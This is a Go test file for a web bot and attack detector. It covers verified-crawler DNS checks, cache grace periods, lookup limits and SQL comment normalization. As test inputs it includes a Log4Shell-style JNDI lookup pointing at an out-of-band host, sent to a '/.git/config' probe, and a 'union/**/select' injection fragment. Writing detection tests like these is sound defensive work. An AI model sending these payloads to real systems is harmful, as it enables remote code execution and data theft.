package detector

import (
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/C0oki3s/veilgate/internal/rules"
)

// A verified bot address is exempt from heuristics but not from decisive
// evidence: a honeypot or payload from it must still be tarpit-eligible.
func TestVerifiedBotKeepsDecisiveEvidence(t *testing.T) {
	s, _ := fixtureScorer()
	s.rules.KnownBots = []rules.KnownBot{{Name: "Googlebot", UA: []string{"googlebot"}, Category: "search", RDNS: []string{".googlebot.com"}}}
	res := &fakeResolver{
		ptr: map[string][]string{"66.249.66.1": {"crawl.googlebot.com."}},
		a:   map[string][]string{"crawl.googlebot.com": {"66.249.66.1"}},
	}
	v := NewBotVerifier(res)
	s.SetBotVerifier(v)
	waitVerdict(v, "66.249.66.1", &s.rules.KnownBots[0])
	r := httptest.NewRequest("GET", "/.git/config?x=${jndi:ldap://a.oast.me/x}", nil)
	r.Header.Set("User-Agent", "Googlebot/2.1")
	sc := s.Score("66.249.66.1", r)
	if !sc.Decisive || sc.Total < 60 {
		t.Fatalf("honeypot+payload from verified bot must stay decisive: total=%d %v", sc.Total, sc.Signals)
	}
	if _, ok := sig(sc, "verified_bot"); !ok {
		t.Fatalf("verified_bot marker should remain: %v", sc.Signals)
	}
}

// Forward-lookup timeouts are inconclusive, not proof of spoofing.
func TestBotVerifierForwardTimeoutStaysPending(t *testing.T) {
	bot := &rules.KnownBot{Name: "Googlebot", RDNS: []string{".googlebot.com"}}
	res := &fakeResolver{
		ptr:    map[string][]string{"66.249.66.1": {"crawl.googlebot.com."}},
		fwdErr: &net.DNSError{Err: "timeout", IsTimeout: true},
	}
	v := NewBotVerifier(res)
	v.Verify("66.249.66.1", bot)
	time.Sleep(50 * time.Millisecond)
	if got := v.Verify("66.249.66.1", bot); got != BotPending {
		t.Fatalf("forward timeout must stay pending, got %v", got)
	}
	// Backed off: no immediate retry.
	calls := res.calls
	v.Verify("66.249.66.1", bot)
	time.Sleep(20 * time.Millisecond)
	if res.calls != calls {
		t.Fatal("inconclusive lookup must back off before retrying")
	}
}

// Distinct addresses can't create unbounded concurrent lookups, and
// addresses inside one IPv6 /64 share a single lookup.
func TestBotVerifierBoundsInflight(t *testing.T) {
	bot := &rules.KnownBot{Name: "Googlebot", RDNS: []string{".googlebot.com"}}
	res := &fakeResolver{block: make(chan struct{})}
	v := NewBotVerifier(res)
	for i := 0; i < 3000; i++ {
		v.Verify(fmt.Sprintf("203.0.%d.%d", i/250, i%250+1), bot)
	}
	for i := 0; i < 500; i++ {
		v.Verify(fmt.Sprintf("2001:db8:1:2::%x", i+1), bot)
	}
	v.mu.Lock()
	n := len(v.inflight)
	v.mu.Unlock()
	close(res.block)
	if n > v.maxInflight {
		t.Fatalf("inflight=%d exceeds bound %d", n, v.maxInflight)
	}
}

// Comment stripping must be linear: 64 KB of /*x*/ stays cheap.
func TestNormalizeCommentFloodIsLinear(t *testing.T) {
	in := strings.Repeat("/*x*/", 65536/5)
	allocs := testing.AllocsPerRun(3, func() { _ = normalizeForMatch(in) })
	var ms1, ms2 runtimeMem
	ms1.read()
	_ = normalizeForMatch(in)
	ms2.read()
	if bytes := ms2.total - ms1.total; bytes > 8<<20 {
		t.Fatalf("normalizing 64 KB comment flood allocated %d bytes (allocs/run %.0f)", bytes, allocs)
	}
	if got := stripSQLComments("union/**/select/*a*/1/*open"); got != "union select 1/*open" {
		t.Fatalf("stripSQLComments: %q", got)
	}
}

// Concurrent identical requests finishing out of order get their own status.
func TestRecordStatusForUsesSequence(t *testing.T) {
	tr := NewTracker(90)
	a := ClientEvent{Timestamp: time.Now(), Path: "/x", Method: "GET", Seq: tr.NextSeq()}
	b := ClientEvent{Timestamp: time.Now(), Path: "/x", Method: "GET", Seq: tr.NextSeq()}
	tr.Record("1.2.3.4", a)
	st := tr.Record("1.2.3.4", b)
	tr.RecordStatusFor("1.2.3.4", a.Seq, 404, "/x", "GET")
	st.mu.Lock()
	defer st.mu.Unlock()
	if st.Events[0].Status != 404 || st.Events[1].Status != 0 {
		t.Fatalf("statuses=[%d,%d], want [404,0]", st.Events[0].Status, st.Events[1].Status)
	}
}

func TestScoreCarriesEventSeq(t *testing.T) {
	s, _ := fixtureScorer()
	a := s.Score("1.2.3.4", browserReq("GET", "/a", "document"))
	b := s.Score("1.2.3.4", browserReq("GET", "/a", "document"))
	if a.EventSeq == 0 || b.EventSeq == a.EventSeq {
		t.Fatalf("event seqs: %d %d", a.EventSeq, b.EventSeq)
	}
}

type runtimeMem struct{ total uint64 }

func (m *runtimeMem) read() {
	var ms runtime.MemStats
	runtime.ReadMemStats(&ms)
	m.total = ms.TotalAlloc
}

// CR-2: a verified crawler whose cached verdict expires mid-crawl keeps its
// exemption while re-verification runs, so its retained history (404s,
// no cookies, fanout) isn't scored all at once.
func TestVerifiedBotStaleWhileRevalidate(t *testing.T) {
	s, tr := newScorer() // real rule pack: history heuristics enabled
	s.rules.KnownBots = []rules.KnownBot{{Name: "Googlebot", UA: []string{"googlebot"}, Category: "search", RDNS: []string{".googlebot.com"}}}
	res := &fakeResolver{
		ptr: map[string][]string{"66.249.66.1": {"crawl.googlebot.com."}},
		a:   map[string][]string{"crawl.googlebot.com": {"66.249.66.1"}},
	}
	v := NewBotVerifier(res)
	s.SetBotVerifier(v)
	waitVerdict(v, "66.249.66.1", &s.rules.KnownBots[0])
	gb := func(path string) *http.Request {
		r := httptest.NewRequest("GET", path, nil)
		r.Header.Set("User-Agent", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)")
		return r
	}
	for i := 0; i < 60; i++ {
		sc := s.Score("66.249.66.1", gb(fmt.Sprintf("/old/post-%d", i)))
		tr.RecordStatusFor("66.249.66.1", sc.EventSeq, 404, fmt.Sprintf("/old/post-%d", i), "GET")
	}
	expire := func() {
		v.mu.Lock()
		for k, e := range v.cache {
			e.expires = time.Now().Add(-time.Second)
			e.staleUntil = e.expires.Add(v.staleGrace)
			v.cache[k] = e
		}
		v.mu.Unlock()
	}

	// Refresh blocked (resolver hangs): the stale verdict still holds.
	block := make(chan struct{})
	res.mu.Lock()
	res.block = block
	res.mu.Unlock()
	expire()
	sc := s.Score("66.249.66.1", gb("/blog/new"))
	if sc.Total != 0 || sc.TarpitEligible(2) {
		t.Fatalf("expired-but-valid verified bot scored %d (families %d): %v", sc.Total, sc.Families, sc.Signals)
	}

	// Control: without any verdict the same history is heavily penalised,
	// so the assertion above is what the grace protects.
	v.mu.Lock()
	saved := v.cache
	v.cache = map[string]botCacheEntry{}
	v.mu.Unlock()
	if sc := s.Score("66.249.66.1", gb("/blog/new2")); sc.Total < 30 {
		t.Fatalf("control: unverified crawl history should score >= 30, got %d %v", sc.Total, sc.Signals)
	}
	close(block)
	time.Sleep(20 * time.Millisecond)
	v.mu.Lock()
	v.cache = saved
	v.mu.Unlock()

	// A transient refresh failure keeps the stale Verified.
	res.mu.Lock()
	res.block, res.err = nil, &net.DNSError{Err: "timeout", IsTimeout: true}
	res.mu.Unlock()
	expire()
	v.Verify("66.249.66.1", &s.rules.KnownBots[0])
	time.Sleep(50 * time.Millisecond)
	if got := v.Verify("66.249.66.1", &s.rules.KnownBots[0]); got != BotVerified {
		t.Fatalf("transient refresh failure must keep stale Verified, got %v", got)
	}

	// Past the grace, verification is required again.
	v.mu.Lock()
	for k, e := range v.cache {
		e.expires, e.staleUntil = time.Now().Add(-2*time.Second), time.Now().Add(-time.Second)
		v.cache[k] = e
	}
	v.mu.Unlock()
	if got := v.Verify("66.249.66.1", &s.rules.KnownBots[0]); got != BotPending {
		t.Fatalf("beyond the stale grace the verdict must be re-established, got %v", got)
	}
}

// CR-3: a transient failure just before the grace deadline must not keep
// serving Verified past it.
func TestStaleVerifiedNeverOutlivesGrace(t *testing.T) {
	bot := &rules.KnownBot{Name: "Googlebot", RDNS: []string{".googlebot.com"}}
	res := &fakeResolver{err: &net.DNSError{Err: "timeout", IsTimeout: true}}
	v := NewBotVerifier(res)
	key := ClientKey("66.249.66.1") + "|" + bot.Name
	v.mu.Lock()
	v.cache[key] = botCacheEntry{verdict: BotVerified,
		expires: time.Now().Add(-time.Hour), staleUntil: time.Now().Add(40 * time.Millisecond)}
	v.mu.Unlock()
	if got := v.Verify("66.249.66.1", bot); got != BotVerified {
		t.Fatalf("inside grace: got %v", got)
	}
	time.Sleep(80 * time.Millisecond) // refresh failed transiently; grace has passed
	if got := v.Verify("66.249.66.1", bot); got == BotVerified {
		t.Fatal("stale Verified served after the grace deadline")
	}
}
